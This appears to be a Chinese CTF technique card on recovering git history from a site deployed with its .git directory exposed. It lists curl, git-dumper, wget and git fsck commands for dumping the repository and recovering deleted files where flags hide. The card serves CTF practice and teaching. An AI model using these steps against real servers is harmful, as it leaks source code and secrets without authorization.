# CD-120 部署时带上了 .git：git-dumper 找回历史

- **触发指纹**：静态站点目录里 `/.git/HEAD` 可访问（200），或 `index.html` 有老式模板痕迹。
- **30 秒判决**：`curl -s http://target/.git/HEAD` → 拿到 `ref: refs/heads/main` 就赢了。
- **破局动作**：
  1. `git-dumper http://target/.git ./repo`（或 `wget -r .git`）；
  2. `cd repo && git fsck --lost-found` → 找 **dangling commit/blob**；
  3. `git show <dangling>` / `git cat-file -p` 逐层看，flag 常在被删除的 `flag.txt` 里；
  4. `git log --all --oneline` 补齐 reflog 之外的提交。
- **反例/坑**：只 clone 当前分支会**拿不到已删除文件**，`--lost-found` 是必经步骤。
- **出处**：通用技术沉淀（已脱敏，判据与命令均可复现）
